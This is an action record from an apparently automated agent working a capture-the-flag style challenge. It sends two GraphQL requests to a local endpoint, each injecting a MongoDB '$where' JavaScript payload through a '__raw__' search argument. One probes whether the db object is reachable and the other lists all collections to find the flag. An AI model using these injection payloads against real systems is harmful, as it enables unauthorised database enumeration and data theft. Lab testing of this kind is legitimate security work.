# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_where_typeof_db","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(typeof db)\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where 抛出 typeof db，判断 Mongo 服务端 JS 沙箱是否能访问 db 对象","tool_name":"do_http_request"},{"identifier":"t2_where_collections","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(db.getCollectionNames().join(','))\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"若 db 可用，枚举数据库内全部集合名以定位 flag/domain 集合","tool_name":"do_http_request"}],"identifier":"probe_mongo_js_scope"}
```

